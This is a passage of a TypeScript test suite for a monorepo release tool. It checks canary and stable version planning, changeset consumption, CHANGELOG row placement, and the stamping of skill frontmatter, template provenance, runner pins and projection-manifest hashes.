  const privateDir = path.join(root, "packages", "pi-core");
  fs.mkdirSync(privateDir, { recursive: true });
  fs.writeFileSync(
    path.join(privateDir, "package.json"),
    JSON.stringify({ name: "@gtrabanco/pi-core", version: "1.0.0", private: true }, null, 2) + "\n",
  );
  const planResult = run(["publish-plan", "--root", root, "--channel", "canary", "--date", "2026-09-16"]);
  assert.equal(planResult.status, 0, planResult.stderr || planResult.stdout);
  assert.doesNotMatch(planResult.stdout, /pi-core/, "a private package never reaches the publish plan TSV");
  assert.match(planResult.stdout, /@gtrabanco\/pi-agentic-workflow/, "the public train still publishes");
  const applyResult = run(["apply", "--root", root, "--base", "1.0.0", "--channel", "stable", "--date", "2026-10-28"]);
  assert.equal(applyResult.status, 0, applyResult.stderr || applyResult.stdout);
  assert.equal(readPkgVersion(root, "@gtrabanco/pi-core"), "1.0.0", "apply never bumps a private package");
  assert.equal(readPkgVersion(root, "@gtrabanco/pi-agentic-workflow"), "1.0.1");
});

test("without v-tags the base falls back to the highest package version (the first release)", () => {
  // packages carry 1.0.0; the repo has no vX.Y.Z tag — the train still computes
  const root = fixture({ changesets: { "a.md": ["pi:minor"] } });
  const result = run(["plan", "--root", root]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  assert.match(result.stdout, /base: 1\.0\.0 \(highest package version — no stable v-tag\)/);
  assert.match(result.stdout, /train version: 1\.1\.0/);
});

test("the base never sits below an already-published package version (a stale v-tag cannot downgrade the train)", () => {
  const root = fixture({ changesets: { "a.md": ["pi:minor"] }, git: true, version: "4.9.0" });
  execFileSync("git", ["-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false", "tag", "v1.0.0"], { cwd: root });
  const result = run(["plan", "--root", root]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  assert.match(result.stdout, /base: 4\.9\.0/);
  assert.match(result.stdout, /train version: 4\.10\.0/);
});

test("publish-plan prints a TSV row for EVERY package (the channel publish job's input — the cut is a full train, owner decision 2026-12-02)", () => {
  const root = fixture({ changesets: { "a.md": ["pi:patch"], "b.md": ["schema:minor"] } });
  const result = run(["publish-plan", "--root", root, "--channel", "canary", "--date", "2026-09-16"]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  const lines = result.stdout.trim().split("\n");
  assert.deepEqual(lines.sort(), [
    "@gtrabanco/agentic-workflow\tagentic-workflow\t1.1.0-canary.20260916.1\tcanary",
    "@gtrabanco/agentic-workflow-schema\tagentic-workflow-schema\t1.1.0-canary.20260916.1\tcanary",
    "@gtrabanco/pi-agentic-workflow\tpi-agentic-workflow\t1.1.0-canary.20260916.1\tcanary",
  ]);
});

// Machine modes print TSV only: a forced --version must not leak the human
// "Canary base forced by operator" note into the stream the publish job's gate
// consumes — its while-loop reads every line as name\tdir\tversion\tttag, so a
// note line becomes a row with an empty dir and the gate runs in the wrong
// directory (observed in CI: /usr/bin/test exited 1).
test("publish-plan with a forced version emits full-train TSV rows only (no human note lines)", () => {
  const root = fixture({ changesets: { "a.md": ["pi:patch"] } });
  const result = run(["publish-plan", "--root", root, "--channel", "canary", "--version", "9.8.7", "--date", "2026-09-16"]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  const lines = result.stdout.trim().split("\n");
  assert.deepEqual(lines.sort(), [
    "@gtrabanco/agentic-workflow\tagentic-workflow\t9.8.7-canary.20260916.1\tcanary",
    "@gtrabanco/agentic-workflow-schema\tagentic-workflow-schema\t9.8.7-canary.20260916.1\tcanary",
    "@gtrabanco/pi-agentic-workflow\tpi-agentic-workflow\t9.8.7-canary.20260916.1\tcanary",
  ]);
  assert.doesNotMatch(result.stdout, /forced by operator/i);
});

test("publish-plan lists nothing when there is no intent at all — no changesets AND no forced version (empty cut, not an error)", () => {
  const root = fixture({ changesets: {} });
  const result = run(["publish-plan", "--root", root, "--channel", "canary", "--date", "2026-09-16"]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  assert.equal(result.stdout.trim(), "");
});

test("publish-plan refuses channel stable (that is apply's job)", () => {
  const root = fixture();
  const result = run(["publish-plan", "--root", root, "--channel", "stable"]);
  assert.equal(result.status, 1);
  assert.match(result.stderr || result.stdout, /apply/);
});

// Owner decision 2026-12-02: the cut is a FULL train — every package carries
// the canary version and every local pin rebinds with it, so the canary's
// dist-tags and in-cut pins never name two trains at once. A cut with no
// intent (no changesets, no forced version) publishes nothing at all.
test("publish-stage versions the full train and rebinds every local pin with it", () => {
  const root = fixture({ changesets: { "all.md": ["pi:patch", "schema:patch", "agentic:patch"] } });
  const result = run(["publish-stage", "--root", root, "--channel", "canary", "--date", "2026-09-16"]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  const canary = "1.0.1-canary.20260916.1";
  for (const name of PACKAGES) assert.equal(readPkgVersion(root, name), canary, `${name} is staged at the channel version`);
  const pi = JSON.parse(fs.readFileSync(path.join(root, "packages", "pi-agentic-workflow", "package.json"), "utf8"));
  assert.equal(pi.dependencies["@gtrabanco/agentic-workflow"], canary);
  assert.equal(pi.dependencies["@gtrabanco/agentic-workflow-schema"], canary);
  // The machine plan is the same TSV publish-plan emits, so the publish loop
  // reads one source of truth for name, directory, version and dist-tag.
  assert.match(result.stdout, /^@gtrabanco\/pi-agentic-workflow\tpi-agentic-workflow\t1\.0\.1-canary\.20260916\.1\tcanary$/m);
  // A channel cut writes nothing durable: no changelog row, no consumed intent.
  assert.doesNotMatch(fs.readFileSync(path.join(root, "CHANGELOG.md"), "utf8"), /canary/);
  assert.equal(fs.existsSync(path.join(root, ".changeset", "all.md")), true);
});

// #710 S2 (frozen-failure A1): the canary stage stamped the manifests and the
// runner pin and never the skills, so the tree a canary tag recorded carried
// `version:` one train behind the package it shipped. The stage now runs the
// same stamp the stable path runs, and reports it, because a silent stamp is a
// stamp nobody can audit in the job log.
test("publish-stage stamps every skill frontmatter at the canary it publishes, and reports the count", () => {
  const root = fixture({ changesets: { "all.md": ["pi:patch", "schema:patch", "agentic:patch"] } });
  const result = run(["publish-stage", "--root", root, "--channel", "canary", "--date", "2026-09-16"]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  const canary = "1.0.1-canary.20260916.1";
  for (const name of ["alpha", "beta"]) {
    const md = fs.readFileSync(path.join(root, "skills", name, "SKILL.md"), "utf8");
    assert.match(md, new RegExp(`^version: ${canary.replace(/\./gu, "\\.")}$`, "m"), `${name} cites the canary it ships with`);
    assert.doesNotMatch(md, /^version: 0\.9\.0$/m, "the previous train is gone, not kept beside the new one");
  }
  assert.match(result.stderr, new RegExp(`2 skill frontmatter\\(s\\) \\+ \\d+ projection hash\\(es\\) rebound at ${canary.replace(/\./gu, "\\.")}`), "the stage reports what it wrote");
});

test("publish-stage cuts an undeclared sibling with the train and rebinds its pin (full train, owner decision 2026-12-02)", () => {
  const root = fixture({ changesets: { "pi-only.md": ["pi:patch"] } });
  const result = run(["publish-stage", "--root", root, "--channel", "canary", "--date", "2026-09-16"]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  assert.equal(readPkgVersion(root, PACKAGES[0]), "1.0.1-canary.20260916.1");
  assert.equal(readPkgVersion(root, PACKAGES[1]), "1.0.1-canary.20260916.1", "an undeclared sibling joins the cut — the canary never names two trains");
  assert.equal(readPkgVersion(root, PACKAGES[2]), "1.0.1-canary.20260916.1", "an undeclared sibling joins the cut — the canary never names two trains");
  const pi = JSON.parse(fs.readFileSync(path.join(root, "packages", "pi-agentic-workflow", "package.json"), "utf8"));
  assert.equal(pi.dependencies["@gtrabanco/agentic-workflow"], "1.0.1-canary.20260916.1");
  assert.equal(pi.dependencies["@gtrabanco/agentic-workflow-schema"], "1.0.1-canary.20260916.1");
});

test("publish-stage refuses channel stable (that is apply's job)", () => {
  const result = run(["publish-stage", "--root", fixture(), "--channel", "stable"]);
  assert.equal(result.status, 1);
  assert.match(result.stderr || result.stdout, /apply/);
});

// External-verify blocker: apply consumed the intent but left the files in
// .changeset/, so the NEXT cut re-consumed them — a patch-only release
// computed the stale minor again and re-printed stale bodies into the notes.
test("apply consumes the changesets it applied (the next cut carries only new intent)", () => {
  const root = fixture({ changesets: { "a.md": ["pi:minor"] }, git: true });
  const applied = run(["apply", "--root", root, "--base", "1.0.0", "--channel", "stable", "--date", "2026-10-28"]);
  assert.equal(applied.status, 0, applied.stderr || applied.stdout);
  assert.equal(
    fs.existsSync(path.join(root, ".changeset", "a.md")),
    false,
    "the applied changeset is consumed — it must not ride into the next cut",
  );
  execFileSync("git", ["-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false", "tag", "v1.1.0"], { cwd: root });
  fs.writeFileSync(
    path.join(root, ".changeset", "b.md"),
    '---\n"@gtrabanco/pi-agentic-workflow": patch\n---\n\nA later patch body line.\n',
  );
  const next = run(["plan", "--root", root]);
  assert.equal(next.status, 0, next.stderr || next.stdout);
  assert.match(next.stdout, /train version: 1\.1\.1/, "a patch-only cut is a patch");
  assert.doesNotMatch(next.stdout, /1\.1\.2/, "the stale minor must not re-apply");
});

test("plan still leaves the changesets in place (read-only by construction)", () => {
  const root = fixture();
  const result = run(["plan", "--root", root, "--base", "1.0.0"]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  assert.equal(fs.existsSync(path.join(root, ".changeset", "the-change.md")), true);
});

// The docstring (and SPEC capability closure) name --dry-run as the plan alias,
// but the flag used to exit 2 as unknown.
test("--dry-run is an accepted alias for plan (SPEC capability-closure Read test)", () => {
  const root = fixture();
  const result = run(["--dry-run", "--version", "4.2.0", "--root", root]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  assert.match(result.stdout, /train version: 4\.2\.0/);
  assert.match(result.stdout, /plan only — nothing written/);
  const applied = run(["apply", "--dry-run", "--root", root]);
  assert.equal(applied.status, 1, "--dry-run never lets apply write");
  assert.match(applied.stderr || applied.stdout, /--dry-run/);
});

// External-verify blocker: --version with a prerelease channel printed
// "Version forced by operator: undefined" and silently ignored the override.
// The canary is a prerelease of the NEXT train: with the pending changesets
// that is the same version the stable plan computes (last stable + the highest
// changeset level). A prerelease built on the already-published stable would
// sort BELOW it, so `@canary` would hand a consumer an older tree than `latest`.
test("the canary base is the next train the stable plan computes", () => {
  const root = fixture({ changesets: { "a.md": ["pi:minor"] } });
  const result = run(["plan", "--root", root, "--channel", "canary", "--date", "2026-09-16"]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  assert.match(result.stdout, /1\.1\.0-canary\.20260916\.1/, "the minor bump is the canary base");
  assert.doesNotMatch(result.stdout, /1\.0\.0-canary/, "the published stable is not the canary base");
});

// The operator-supplied version is a VARIABLE, never a literal in the pipeline:
// it forces the canary base (the stable train version it will become).
test("--version forces the canary base and never prints undefined", () => {
  const root = fixture({ changesets: { "a.md": ["pi:patch"] } });
  const result = run(["plan", "--root", root, "--channel", "canary", "--version", "9.8.7", "--date", "2026-09-16"]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  assert.match(result.stdout, /9\.8\.7-canary\.20260916\.1/);
  assert.match(result.stdout, /Canary base forced by operator: 9\.8\.7/);
  assert.doesNotMatch(result.stdout, /undefined/);
});

test("a non-X.Y.Z canary base is refused instead of guessed", () => {
  const root = fixture({ changesets: { "a.md": ["pi:patch"] } });
  for (const value of ["9.8", "v9.8.7", "latest"]) {
    const result = run(["plan", "--root", root, "--channel", "canary", "--version", value]);
    assert.equal(result.status, 1, `${value} must be refused`);
    assert.match(result.stderr || result.stdout, /--version must be a stable X\.Y\.Z version/);
  }
});

// F4: the locator read the first "|---|" ANYWHERE after the heading, so a grid
// belonging to a LATER table (or a "|---|" inside a row's prose) anchored this
// package's row and it landed in the wrong table. The grid must be the line
// directly under this table's own header row, or apply refuses.
test("apply refuses to anchor a companion row on another table's grid", () => {
  const root = fixture({ changesets: { "a.md": ["pi:patch"] } });
  const changelogPath = path.join(root, "CHANGELOG.md");
  const text = fs.readFileSync(changelogPath, "utf8");
  // Remove ONLY the first (pi) table's grid; the others keep theirs.
  const stripped = text.replace("| Version | Date | Type | What changed |\n|---|---|---|---|\n", "| Version | Date | Type | What changed |\n");
  assert.notEqual(stripped, text, "the fixture carries a grid to strip");
  fs.writeFileSync(changelogPath, stripped);
  const result = run(["apply", "--root", root, "--base", "1.0.0", "--channel", "latest", "--date", "2026-10-28"]);
  assert.equal(result.status, 1, "a grid-less table never borrows a neighbour's grid");
  assert.equal(readPkgVersion(root, PACKAGES[0]), "1.0.0", "nothing is written when the anchor is missing");
});

test("apply refuses to anchor a companion row on a |---| inside row prose", () => {
  const root = fixture({ changesets: { "a.md": ["pi:patch"] } });
  const changelogPath = path.join(root, "CHANGELOG.md");
  const text = fs.readFileSync(changelogPath, "utf8");
  const stripped = text
    .replace("| Version | Date | Type | What changed |\n|---|---|---|---|\n", "| Version | Date | Type | What changed |\n")
    .replace("| 1.0.0 | 2026-01-01 | — | First versioned release |", "| 1.0.0 | 2026-01-01 | — | The literal |---| in prose is not a grid |");
  fs.writeFileSync(changelogPath, stripped);
  const result = run(["apply", "--root", root, "--base", "1.0.0", "--channel", "latest", "--date", "2026-10-28"]);
  assert.equal(result.status, 1, "prose cannot satisfy the grid requirement");
});

// A companion table without its |---| grid used to corrupt the CHANGELOG
// silently: indexOf("|---|", idx) returned -1 and the row landed at offset 1.
test("apply fails closed on a companion table missing its grid — nothing is written", () => {
  const root = fixture({ changesets: { "a.md": ["pi:patch"] } });
  const changelogPath = path.join(root, "CHANGELOG.md");
  fs.writeFileSync(changelogPath, fs.readFileSync(changelogPath, "utf8").replaceAll("|---|---|---|---|\n", ""));
  const result = run(["apply", "--root", root, "--base", "1.0.0", "--channel", "stable", "--date", "2026-10-28"]);
  assert.equal(result.status, 1);
  assert.match(result.stderr || result.stdout, /\|---\|/);
  assert.equal(readPkgVersion(root, PACKAGES[0]), "1.0.0", "the pre-flight runs before any write");
  assert.equal(fs.existsSync(path.join(root, ".changeset", "a.md")), true, "nothing consumed on a failed apply");
});

// D-40-14: skills carry the train version — stamped by code at apply time,
// never by a per-skill prose bump. A skill without a version line gains one.
test("apply stamps every skill's frontmatter with the train version", () => {
  const root = fixture({ changesets: { "a.md": ["pi:minor"] } });
  const result = run(["apply", "--root", root, "--base", "1.0.0", "--channel", "stable", "--date", "2026-10-28"]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  for (const name of ["alpha", "beta"]) {
    const md = fs.readFileSync(path.join(root, "skills", name, "SKILL.md"), "utf8");
    assert.match(md, /^version: 1\.1\.0$/m, `${name} carries the train version`);
  }
  assert.match(result.stdout, /skills: 2 SKILL\.md frontmatter\(s\) stamped/);
});

test("a prerelease cut never stamps the repo's skills", () => {
  const root = fixture({ changesets: { "a.md": ["pi:patch"] } });
  const before = fs.readFileSync(path.join(root, "skills/alpha/SKILL.md"), "utf8");
  const result = run(["plan", "--root", root, "--base", "1.0.0", "--channel", "canary", "--date", "2026-09-16"]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  assert.equal(fs.readFileSync(path.join(root, "skills/alpha/SKILL.md"), "utf8"), before);
});

// D-40-15: skill entries feed the train level (a skill's severity is content
// severity — skills ride the pi package), and the changelog row names them.
test("a skill-declaring changeset feeds the train level and names the skills in the changelog", () => {
  const root = fixture({ changesets: {} });
  fs.writeFileSync(
    path.join(root, ".changeset", "mixed.md"),
    '---\n"@gtrabanco/pi-agentic-workflow": patch\n"unit-lane": major\n---\n\nThe lane contract changes.\n',
  );
  const result = run(["apply", "--root", root, "--base", "1.0.0", "--channel", "stable", "--date", "2026-10-28"]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  assert.match(result.stdout, /train version: 2\.0\.0/, "the skill's major wins the train");
  const changelog = fs.readFileSync(path.join(root, "CHANGELOG.md"), "utf8");
  const row = changelog.split("\n").find((l) => l.startsWith("| 2.0.0 |")) ?? "";
  assert.match(row, /\(skills: unit-lane\)/, "the affected skill is named from the entry, not the body");
  assert.match(row, /The lane contract changes\./);
});

test("the .changeset directory survives a cut that consumes every intent file", () => {
  const root = fixture({ changesets: { "a.md": ["pi:patch"] } });
  fs.writeFileSync(path.join(root, ".changeset", ".gitkeep"), "");
  const result = run(["apply", "--root", root, "--base", "1.0.0", "--channel", "stable", "--date", "2026-10-28"]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  assert.equal(fs.existsSync(path.join(root, ".changeset", ".gitkeep")), true, ".gitkeep keeps the empty dir alive");
  assert.equal(fs.existsSync(path.join(root, ".changeset", "a.md")), false);
});

// D-40-16: a changeset declaring several packages routes each body to its own
// section; skill-declaring changesets ride the skills-content package's row;
// a train-bumped package with nothing declared says so — never a mis-attributed
// or empty section.
test("each change lands in its own package's section, skills ride pi, undeclared packages say so", () => {
  const root = fixture({ changesets: {} });
  fs.writeFileSync(path.join(root, ".changeset", "schema.md"),
    '---\n"@gtrabanco/agentic-workflow-schema": minor\n---\n\nSchema-only body.\n');
  fs.writeFileSync(path.join(root, ".changeset", "lane.md"),
    '---\n"@gtrabanco/pi-agentic-workflow": patch\n"unit-lane": patch\n---\n\nLane body.\n');
  const result = run(["apply", "--root", root, "--base", "1.0.0", "--channel", "stable", "--date", "2026-10-28"]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  const changelog = fs.readFileSync(path.join(root, "CHANGELOG.md"), "utf8");
  const sectionOf = (name: string) => changelog.slice(changelog.indexOf(`#### [\`${name}\`]`));
  const schemaRow = sectionOf("@gtrabanco/agentic-workflow-schema").split("\n").find((l) => l.startsWith("| 1.1.0 |")) ?? "";
  const piRow = sectionOf("@gtrabanco/pi-agentic-workflow").split("\n").find((l) => l.startsWith("| 1.1.0 |")) ?? "";
  const crateRow = sectionOf("@gtrabanco/agentic-workflow").split("\n").find((l) => l.startsWith("| 1.1.0 |")) ?? "";
  assert.match(schemaRow, /Schema-only body\./);
  assert.doesNotMatch(schemaRow, /Lane body\./, "the schema section does not carry pi's change");
  assert.match(piRow, /Lane body\. \(skills: unit-lane\)/);
  assert.doesNotMatch(piRow, /Schema-only body\./, "the pi section does not carry schema's change");
  assert.match(crateRow, /Unified train bump/, "a package with nothing declared says so explicitly");
});

// ── The canary base feeds the stable suggestion (promotion) ──────────────────
//
// Operator flow: cut a canary with the forced base 5.0.0 (or let the plan
// compute it), keep working, then decide stable. A canary cut never tags a
// stable version and never consumes the changesets, so the channel tags
// (v5.0.0-canary.*) are the ONLY durable record that the next train was
// already named. The stable suggestion must not suggest below it: promoting
// the canary IS a stable cut, with or without new pending changesets, and
// the stable pointer, `latest` and `canary` all land on the same version.

/** Last stable 4.9.0 + a canary of the next train already cut at base 5.0.0. */
function canaryFixture() {
  const root = fixture({ changesets: {}, version: "4.9.0", git: true });
  execFileSync("git", ["-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false", "tag", "v4.9.0"], { cwd: root });
  execFileSync("git", ["-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false", "tag", "v5.0.0-canary.20260101.1"], { cwd: root });
  return root;
}

test("the stable suggestion is the canary base (promotion) with no pending changesets", () => {
  const root = canaryFixture();
  const result = run(["plan", "--root", root, "--channel", "stable"]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  assert.match(result.stdout, /train version: 5\.0\.0/, "the canary base is the stable suggestion");
  assert.match(result.stdout, /4\.9\.0 → 5\.0\.0/, "the train moves to the canary base");
});

test("the stable suggestion is the canary base when it sits above the changeset-derived version", () => {
  const root = canaryFixture();
  fs.writeFileSync(
    path.join(root, ".changeset", "late.md"),
    '---\n"@gtrabanco/pi-agentic-workflow": patch\n---\n\nLate change body.\n',
  );
  const result = run(["plan", "--root", root, "--channel", "stable"]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  assert.match(result.stdout, /train version: 5\.0\.0/, "4.9.1 is below the canary base — the base wins");
});

test("the canary suggestion continues from the canary base, not the last stable", () => {
  const root = canaryFixture();
  const result = run(["plan", "--root", root, "--channel", "canary", "--date", "2026-09-16"]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  assert.match(result.stdout, /5\.0\.0-canary\.20260916\.1/);
  assert.doesNotMatch(result.stdout, /4\.9\.0-canary/, "the last stable is never the canary base once 5.0.0 was named");
});

test("a recut of the same canary base on the same day increments the counter (.2 because .1 exists)", () => {
  const root = canaryFixture();
  execFileSync("git", ["-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false", "tag", "v5.0.0-canary.20260916.1"], { cwd: root });
  const result = run(["plan", "--root", root, "--channel", "canary", "--date", "2026-09-16"]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  assert.match(result.stdout, /5\.0\.0-canary\.20260916\.2\b/);
});

test("promotion apply cuts the stable train from the canary base without changesets", () => {
  const root = canaryFixture();
  const result = run(["apply", "--root", root, "--channel", "stable"]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  for (const name of PACKAGES) {
    assert.equal(readPkgVersion(root, name), "5.0.0", `${name} carries the promoted train`);
  }
});

test("a canary base already cut as stable refuses to re-promote", () => {
  const root = canaryFixture();
  execFileSync("git", ["-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false", "tag", "v5.0.0"], { cwd: root });
  const result = run(["plan", "--root", root, "--channel", "stable"]);
  assert.equal(result.status, 1, "v5.0.0 already exists as a stable tag — the suggestion would collide");
  assert.match(result.stderr || result.stdout, /5\.0\.0/);
});

// #462: the unit-doc templates carry a `doc-provenance@1` stamp whose forensic
// half is the train version. Stamped by code at apply time for the same reason
// skill frontmatter is (D-40-14): a version literal maintained by hand is the
// defect the stamp exists to remove. The stamper updates the block in place and
// never touches the template's body.
const TEMPLATE_STAMP_DIRS = [
  "docs/features/_TEMPLATE",
  "docs/fix/_TEMPLATE",
  "template/docs/features/_TEMPLATE",
  "template/docs/fix/_TEMPLATE",
];

const STAMPED_TEMPLATE = [
  "# NN — example",
  "",
  "> one line",
  "",
  "```text",
  "doc-provenance@1",
  "written_by: agentic-workflow@0.9.0",
  "schema: @gtrabanco/agentic-workflow-schema@0.9.0",
  "format: unit-doc@2",
  'grammars: {"findings-table":1,"log-kind":1,"obligations":1,"unit-doc":1}',
  "```",
  "",
  "## Specs",
  "",
  "x",
  "",
].join("\n");

function withTemplates(root: string) {
  for (const dir of TEMPLATE_STAMP_DIRS) {
    fs.mkdirSync(path.join(root, dir), { recursive: true });
    fs.writeFileSync(path.join(root, dir, "SPEC.md"), STAMPED_TEMPLATE);
  }
  return root;
}

test("apply stamps the unit-doc templates' provenance block with the train version", () => {
  const root = withTemplates(fixture({ changesets: { "a.md": ["pi:minor"] } }));
  const result = run(["apply", "--root", root, "--base", "1.0.0", "--channel", "stable", "--date", "2026-10-28"]);
  assert.equal(result.status, 0, result.stderr || result.stdout);
  for (const dir of TEMPLATE_STAMP_DIRS) {
    const text = fs.readFileSync(path.join(root, dir, "SPEC.md"), "utf8");
    assert.match(text, /^written_by: agentic-workflow@1\.1\.0$/m, `${dir}: the writer names the train version`);
    assert.match(text, /^schema: @gtrabanco\/agentic-workflow-schema@1\.1\.0$/m, `${dir}: the forensic pair moves together`);
    assert.match(text, /^format: unit-doc@2$/m, `${dir}: the carrier axis is untouched`);
    assert.match(text, /^## Specs$/m, `${dir}: the template body is untouched`);
  }
  assert.match(result.stdout, /templates: 4 unit-doc provenance stamp\(s\) stamped/);
});

test("plan never rewrites the templates, and a tree without them is a clean zero", () => {
  const root = withTemplates(fixture({ changesets: { "a.md": ["pi:minor"] } }));
  const before = fs.readFileSync(path.join(root, TEMPLATE_STAMP_DIRS[0], "SPEC.md"), "utf8");
  const planned = run(["plan", "--root", root, "--base", "1.0.0", "--channel", "stable"]);
  assert.equal(planned.status, 0, planned.stderr || planned.stdout);
  assert.equal(fs.readFileSync(path.join(root, TEMPLATE_STAMP_DIRS[0], "SPEC.md"), "utf8"), before);

  const bare = fixture({ changesets: { "a.md": ["pi:minor"] } });
  const applied = run(["apply", "--root", bare, "--base", "1.0.0", "--channel", "stable", "--date", "2026-10-28"]);
  assert.equal(applied.status, 0, applied.stderr || applied.stdout);
  assert.match(applied.stdout, /templates: 0 unit-doc provenance stamp\(s\) stamped/, "a project without the template scaffold is not a failure");
});

// Issue #723: the pin lives inside the span a projection rule hash-binds, so
// every stamp (stable `apply`, canary `publish-stage`) rewrites bytes the pi
// bundle's projection binds by digest. The stampers must re-derive that binding
// from the projection engine itself — the digests its own refusal prints — and
// rewrite the manifest beside the pin they stamped.

const PROJECTION_MANIFEST_REL = "packages/pi-agentic-workflow/projection-manifest.json";

/** The stale-stamp reproducer: a runner pin file whose pin line sits inside a
 *  pointerized `## The invocation` section, plus a manifest hash-bound to the
 *  PRE-stamp body — exactly the shape the committed tree carries since #679. */
function withProjectionPin(root: string, pin = "0.0.1") {
  const file = path.join(root, RUNNER_PIN_REL);
  fs.mkdirSync(path.dirname(file), { recursive: true });
  fs.mkdirSync(path.join(root, path.dirname(PROJECTION_MANIFEST_REL)), { recursive: true });
  const text = [
    "# The pin",
    "",
    "## The invocation",
    "",
    "The pinned invocation; stamped at release time:",
    "",
    "```text",
    "runner-pin@1",
    "field | value",
    `invocation | bunx @gtrabanco/agentic-workflow@${pin} <subcommand> [args...]`,
    "```",
    "",
    "## The set",
    "",
    "Fallback candidates live here, outside the removed section.",
    "",
  ].join("\n");
  fs.writeFileSync(file, text);
  const rule = {
    id: "fixture-invocation-not-shipped",
    op: "pointerize",
    source: RUNNER_PIN_REL,
    selector: { path: ["The pin", "The invocation"] },
    enforcingCommand: "runner resolve",
    // The digest the engine itself computes over the PRE-stamp body.
    contentHash: reboundContentHashes(text, [{
      id: "fixture-invocation-not-shipped",
      op: "pointerize",
      source: RUNNER_PIN_REL,
      selector: { path: ["The pin", "The invocation"] },
      enforcingCommand: "runner resolve",
      contentHash: "",
    }], RUNNER_PIN_REL)[0].contentHash,
  };
  fs.writeFileSync(
    path.join(root, PROJECTION_MANIFEST_REL),
    JSON.stringify({ contract: "agentic-workflow/projection-manifest", version: 1, rules: [rule] }, null, 2) + "\n",
  );
  return file;
}

const readManifest = (root: string) => JSON.parse(fs.readFileSync(path.join(root, PROJECTION_MANIFEST_REL), "utf8"));

test("apply rebinds the projection digest the pin stamp invalidated (issue #723)", () => {
  const root = fixture({ changesets: { "a.md": ["agentic:minor"] } });
  withProjectionPin(root, "0.0.1");
  const applied = run(["apply", "--root", root, "--base", "1.0.0", "--channel", "stable", "--date", "2026-11-12"]);
  assert.equal(applied.status, 0, applied.stderr || applied.stdout);
  assert.match(applied.stdout, /projection: rebound 1 contentHash/, "the rebind is reported, never silent");
  // The rebound digest is the ENGINE's own for the stamped bytes — the same
  // value the bundle's hash-mismatch refusal prints — and the bundle now
  // applies clean against the stamped source.
  const stamped = fs.readFileSync(path.join(root, RUNNER_PIN_REL), "utf8");
  const expected = reboundContentHashes(stamped, [readManifest(root).rules[0]], RUNNER_PIN_REL)[0].contentHash;
  assert.equal(readManifest(root).rules[0].contentHash, expected);
});

test("a stamp that leaves the bound bytes alone rebinds nothing", () => {
  const root = fixture({ changesets: { "a.md": ["agentic:minor"] } });
  withProjectionPin(root, "1.1.0");
  const applied = run(["apply", "--root", root, "--base", "1.0.0", "--channel", "stable", "--date", "2026-11-12"]);
  assert.equal(applied.status, 0, applied.stderr || applied.stdout);
  assert.doesNotMatch(applied.stdout, /projection: rebound/, "no digest moved, so no rebind line");
  assert.match(applied.stdout, /runner: .*already carried it/, "the pin was already at the train version");
});

test("publish-stage rebinds the staged digest and prints the restore that covers the manifest", () => {
  const root = fixture({ changesets: { "a.md": ["agentic:minor"] } });
  withProjectionPin(root, "1.0.0");
  const staged = run(["publish-stage", "--root", root, "--base", "1.0.0", "--channel", "canary", "--date", "2026-11-12"]);
  assert.equal(staged.status, 0, staged.stderr || staged.stdout);
  const prerelease = / at (\d+\.\d+\.\d+-canary\.\d{8}\.\d+)/u.exec(staged.stderr)?.[1];
  assert.ok(prerelease, staged.stderr);
  assert.match(staged.stderr, /\+ 1 projection hash\(es\) rebound/u, "the stage reports the rebound it wrote");
  const stamped = fs.readFileSync(path.join(root, RUNNER_PIN_REL), "utf8");
  const expected = reboundContentHashes(stamped, [readManifest(root).rules[0]], RUNNER_PIN_REL)[0].contentHash;
  assert.equal(readManifest(root).rules[0].contentHash, expected, "the staged manifest binds the canary-stamped bytes");

  const planned = run(["plan", "--root", root, "--base", "1.0.0", "--channel", "canary", "--date", "2026-11-12"]);
  assert.equal(planned.status, 0, planned.stderr || planned.stdout);
  assert.match(planned.stdout, /git checkout -- packages\/\*\/package\.json packages\/pi-agentic-workflow\/projection-manifest\.json/, "the restore the cut prints covers the rebound manifest");
});

// ── The runner pin (feature 91, issue #352) ────────────────────────────────
// `skills/runner-contract/references/RUNNER.md` carries the repository's only
// runner version literal. A release stamps it, and a canary stages it in-cut
// beside the manifests so the published canary cites itself and the committed
// pin stays stable.

const RUNNER_PIN_REL = "skills/runner-contract/references/RUNNER.md";

/** Write the pin file into a fixture at `version`; absent → the tree has none. */
function withRunnerPin(root: string, version: string) {
  const file = path.join(root, RUNNER_PIN_REL);
  fs.mkdirSync(path.dirname(file), { recursive: true });
  fs.writeFileSync(
    file,
    [
      "# The runner — one invocation, one pin",
      "",
      "```text",
      "runner-pin@1",
      "# channel: stable",
      "field | value",
      `invocation | bunx @gtrabanco/agentic-workflow@${version} <subcommand> [args...]`,
      "```",
      "",
    ].join("\n"),
  );
  return file;
}

test("apply stamps the runner pin, one line, and only the runner's own scope", () => {
  const root = fixture({ changesets: { "a.md": ["agentic:minor"] } });
  const file = withRunnerPin(root, "0.0.1");
  const applied = run(["apply", "--root", root, "--base", "1.0.0", "--channel", "stable", "--date", "2026-11-12"]);
  assert.equal(applied.status, 0, applied.stderr || applied.stdout);
